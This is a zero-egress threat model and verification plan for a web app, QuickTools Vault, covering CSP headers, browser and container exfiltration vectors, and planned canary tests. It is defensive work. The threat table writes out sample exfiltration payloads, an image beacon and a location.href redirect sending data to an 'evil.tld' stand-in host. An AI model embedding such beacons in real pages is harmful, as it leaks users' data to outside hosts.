# Zero-Egress Threat Model & Verification Plan — QuickTools Vault (`v4.0`)

> **Status:** `TESTED` *(Positive HAR & Redaction Canary)* | `PARTIAL` *(Negative-Canary Egress & Docker `--internal` Pending)*  
> **Parent Hub:** [canonical-blueprint-v4.0.md](./canonical-blueprint-v4.0.md) | **Grounded In:** `src/proxy.ts` (`L1–L59`), `Dockerfile`, `docker-compose.yml`, `tests/e2e/zero-egress.spec.ts`

---

## 1. Security Position: Enforcement vs. Certification

`connect-src 'none'` (or `connect-src 'self' blob: data:`) is **not** a complete zero-egress certification. QuickTools Vault strictly distinguishes five maturity layers:
1. **Policy Configuration** — HTTP headers in `src/proxy.ts` and container flags in `docker-compose.yml` (`IMPLEMENTED`).
2. **Technical Enforcement** — Browser CSP engine + OS container namespaces blocking unauthorized calls (`IMPLEMENTED` for Ring 1 CSP; `PARTIAL` for Docker `--internal`).
3. **Observed Behavior** — Automated Playwright HAR audit across 101 routes (`TESTED` — `security/zero-egress-report.json`).
4. **Adversarial Negative Testing** — Intentional exfiltration canary tests proving the audit suite catches leaks (`NOT STARTED` — tracked as `C-05`).
5. **Independent Security Certification** — Third-party penetration test / SOC 2 / ISO 27001 (`NOT STARTED` — not claimed).

---

## 2. Exact Current State of `src/proxy.ts` vs. Target Ring Profiles (`C-03`)

Inspected directly in `src/proxy.ts` (`L10–L44`, commit `7f3f248`):

| Header / Directive | Current Ring 1 (`src/proxy.ts`) | Gap / Nuance (`C-03`) | Target Hardened Ring 1 | Target Ring 2 Sandbox Iframe |
| :--- | :--- | :--- | :--- | :--- |
| `default-src` | `'self'` | Baseline fallback | `'self'` | `'none'` |
| `script-src` | `'self' 'nonce-<uuid>' 'strict-dynamic' 'wasm-unsafe-eval'` | `'unsafe-eval'` only in `NODE_ENV=development` | Same (no `'unsafe-inline'`) | `'nonce-<uuid>' 'wasm-unsafe-eval'` |
| `style-src` | `'self' 'unsafe-inline'` | Required by Tailwind runtime styles | Same | `'nonce-<uuid>'` or `'unsafe-inline'` |
| `connect-src` | `'self' blob: data:` | Required for Next.js RSC client nav + local Blob/PDF worker; **blocks all external origins** | `'self' blob: data:` | `'none'` |
| `img-src` / `media-src` | `'self' data: blob:` | Blocks external image/media beacon URLs | Same | `data: blob:` |
| `font-src` | `'self' data:` (`L15`) | Blocks external font CDN fetches | Same | `data:` |
| `worker-src` | `'self' blob:` | Serves local `/vendor/pdfjs/pdf.worker.min.mjs` | Same | `blob:` |
| `frame-src` | `'none'` (`L19` — added in pre-launch hardening) | **`C-03` Closed (`EV-15`)** | `'none'` | `'none'` |
| `object-src` / `frame-ancestors` | `'none'` / `'none'` | Blocks Flash/plugins and clickjacking | Same | `'none'` / host allowlist |
| `form-action` / `base-uri` | `'self'` / `'self'` | Blocks cross-origin form exfiltration & base-tag hijacking | Same | `'none'` / `'none'` |
| `Referrer-Policy` | `no-referrer` | Prevents URL/path leakage on outbound links | Same | `no-referrer` |
| `X-Content-Type-Options` | `nosniff` (`L39`) | Prevents MIME-sniffing script execution | Same | `nosniff` |
| `Permissions-Policy` | `geolocation=(), camera=(self), microphone=(self), payment=(), usb=()` | Camera/mic scoped to `(self)` for QR reader & local STT | Same | All `()` denied unless delegated |

*Matcher Scope Note (`src/proxy.ts` `L48–L58`):* `config.matcher` intentionally excludes static/framework assets (`api`, `_next/static`, `_next/image`, `favicon.ico`, `sw.js`, `manifest.webmanifest`, `icon-*.png`, `vendor/.*`) and Next.js router prefetch requests (`next-router-prefetch` / `purpose: prefetch`) from per-request nonce injection.

---

## 3. Comprehensive Threat Inventory & Attack Surfaces

### 3.1 Browser & Frontend Exfiltration Surface
| # | Threat / Bypass Vector | Mechanism | Current Ring 1 Mitigation (`810ed2a`) | Residual Risk & Required Control |
| :---: | :--- | :--- | :--- | :--- |
| **B-01** | **Subresource Beacon Leakage** | Encoding sensitive text in `<img src="https://evil.tld/?d=...">`, `<link rel="prefetch">`, or CSS `url(...)` | Blocked by `img-src 'self' data: blob:` and `default-src 'self'` | Add negative-canary Playwright test injecting `<img>` & `<link>` probes (`C-05`). |
| **B-02** | **Top-Level Navigation & Form Exfiltration** | `location.href = 'https://evil.tld/?d=...'`, `<meta http-equiv="refresh">`, `window.open()`, or external OS URI schemes bypass `connect-src` | First-party code only in Ring 1; `form-action 'self'` | Enforce parent `frame-src`, `form-action 'none'`, `sandbox` without `allow-popups`/`allow-top-navigation`, and navigation negative-canary tests in Ring 2. |
| **B-03** | **WebRTC (ICE/STUN/TURN), WebTransport, WebSocket & DNS Prefetch** | **`connect-src 'none'` does NOT block `RTCPeerConnection` STUN/TURN/ICE UDP/TCP traffic or DNS lookups**; `<link rel="dns-prefetch">` leaks DNS queries; `src/proxy.ts` omits `X-DNS-Prefetch-Control: off` | WS/WebTransport blocked by `connect-src 'self' blob: data:`; no WebRTC used in Ring 1 | Add `X-DNS-Prefetch-Control: off`; in Ring 2 require static AST rejection + runtime removal of `RTCPeerConnection` + OS/container egress block + WebRTC negative-canary test. |
| **B-08** | **Direct-URL Sandbox Escape, Parent-Child Messaging & Cross-Origin Isolation** | Opening a Ring 2 bundle URL directly in a top-level tab bypasses `<iframe sandbox>`; `event.origin` is `"null"` for all opaque iframes; missing `COOP`/`COEP`/`CORP` weakens Spectre/WASM isolation | Ring 2 unbuilt (`0%` in code); Ring 1 has no third-party code | Serve Ring 2 bundles exclusively from a **cookieless sandbox domain** (`<hash>.sandbox.*`) with **HTTP `Content-Security-Policy: sandbox allow-scripts; default-src 'none'`** response header *(never `<meta>`, which ignores `sandbox`)*, `MessageChannel` binding, `COOP`/`COEP`/`CORP`, and iframe teardown on tool switch. |
| **B-04** | **DOM XSS via Tool Preview Rendering** | Unsanitized Markdown/HTML rendering inside tool previews | **Fixed in `ca7b744`:** Allowlist sanitizer `src/lib/security/sanitize-html.ts` + OWASP unit test | Maintain static regression test on all `dangerouslySetInnerHTML` usages. |
| **B-05** | **PDF Redaction Text-Layer / Metadata Leakage** | Drawing black vector boxes over selectable PDF text or retaining Info dictionary | **Fixed & tested in `0ff8cff`:** `PdfRedactor.tsx` rebuilds fresh `PDFDocument.create()`, strips Info metadata, rasterizes at `2.2x` JPEG `0.92`; Canary Test #6 passes | Document large-PDF (>100 pages) browser memory limits honestly for buyers. |
| **B-06** | **Local-Only Speech / PDF Worker Cloud Fallback** | Browser `SpeechRecognition` or `pdfjs-dist` CDN worker phoning home | Local worker `/vendor/pdfjs/pdf.worker.min.mjs` + `isEvalSupported: false`; TTS filters `localService === true`; STT enforces `processLocally = true` | Covered by existing code inspection; retain in E2E regressions. |
| **B-07** | **Browser Extensions & Privileged Host Context** | Malicious corporate/user browser extensions can inspect page DOM outside CSP | **Out of application trust boundary** (explicit security assumption) | Document clearly in IT Security Packet: endpoint hygiene remains buyer's responsibility. |

### 3.2 Container, OS & Network Runtime Surface
| # | Threat / Vector | Current Control (`Dockerfile` / `docker-compose.yml`) | Residual Risk & Target Control |
| :---: | :--- | :--- | :--- |
| **R-01** | **Container Outbound Egress (IPv4/IPv6/DNS/Metadata `169.254.169.254`)** | Stateless app makes zero outbound calls; `NEXT_TELEMETRY_DISABLED=1` | **Gap (`C-05`):** Add optional `internal: true` Docker network profile in `docker-compose.airgap.yml` + CI `docker-smoke` check on a Docker `--internal` network (no internet gateway). |
| **R-02** | **Container Privilege Escalation & Filesystem Tampering** | Non-root `nextjs:nodejs` (`UID 1001`), `read_only: true`, `tmpfs /tmp:noexec,nosuid,size=32m`, `no-new-privileges:true`, `cap_drop: ALL` | Strong baseline; pin base image digest (`node:24-alpine@sha256:...`) for air-gapped enterprise releases. |
| **R-03** | **Supply-Chain & Dependency Compromise** | `npm ci --ignore-scripts` in `Dockerfile`, `npm run audit:cve` (`0` High/Critical CVEs), `security/sbom.cyclonedx.json` (`73` prod components, `0` GPL/AGPL) | Add OpenSSF **SLSA provenance** & Cosign image signing for Enterprise Air-Gapped `.tar` releases (Phase 2). |
| **R-04** | **Secrets / Environment Leakage** | Zero backend DB or runtime secrets required; `.env.local` excluded from git & `.dockerignore` | Never inject sensitive API keys into `NEXT_PUBLIC_*` variables. |

### 3.3 Data & Multi-Tool Attack Surface (Phase 2 Ring 2 Preparation)
- **Cross-Tool Storage Access:** Ring 1 tools are first-party and share only non-sensitive UI preferences (`localStorage` favorites/recents); sensitive file buffers stay in ephemeral React/Worker memory and are revoked via `src/hooks/useObjectUrl.ts`. Ring 2 tools will have **opaque `null` origins** preventing any cross-tool storage access.
- **Malicious Tool Updates / Dependency Substitution (Ring 2):** Mitigated by immutable versioned bundles (`@creator/tool@semver`), lockfile integrity hashes, and automated re-verification on every version bump.

---

## 4. Verification Plan & Acceptance Criteria

| Verification Check | Method | Current Status (`810ed2a`) | Acceptance Criterion |
| :--- | :--- | :---: | :--- |
| **V-01: Positive HAR Zero-Egress** | `npm run test:egress` (`tests/e2e/zero-egress.spec.ts`) | `[VERIFIED — INSPECTED]` *(Prior HAR Artifact `2026-12-14T00:41:13Z`, `EV-04`; `100/100` live smoke `TESTED` in `EV-12`)* | `0` external requests, `0` missing CSP headers, `0` page errors across `/` and all 100 tools (`101/101` routes; `/intranet` verified separately by `V-03`). |
| **V-02: Destructive PDF Redaction Canary** | `tests/e2e/flagship-functional.spec.ts` Test #6 | `TESTED` (`PASS` in `0ff8cff`) | Canary `SSN-123-45-6789` absent from both raw `latin1` PDF bytes and `pdfjs-dist` text extraction (`''`). |
| **V-03: `/intranet` Brief Zero-Egress** | `tests/e2e/flagship-functional.spec.ts` Test #7 | `TESTED` (`PASS` in `0ff8cff`) | Valid `%PDF-` generated locally with `0` external network requests under per-request CSP nonce. |
| **V-04: CVE & SBOM Gate** | `npm run audit:cve` + `npm run sbom` | `TESTED` (`0` High/Crit CVEs, `73` comps) | Zero High/Critical production CVEs; CycloneDX JSON valid; zero GPL/AGPL licenses. |
| **V-05: Negative-Canary Egress Test (`C-05`)** | Playwright CDP `Network.requestWillBeSent` + intentional `fetch()`, `XHR`, `sendBeacon`, `WebSocket`, `<img>`, `<link rel="dns-prefetch">`, `location.href`, `<form>`, `window.open()`, and `RTCPeerConnection` STUN/ICE probes | `NOT STARTED` (Queued post-`EXP-003`) | Harness MUST fail loudly when any external egress probe (including WebRTC/navigation) is injected, proving the detector is not a false-green check. |
| **V-06: Air-Gapped Container Smoke (`C-05`)** | GitHub Actions `docker-smoke` with `--internal` network / egress block | `PARTIAL` (HTTP 200 smoke active; `--internal` pending) | Container starts healthy and serves `/` + `/tools/pdf-redactor` with zero outbound internet access. |
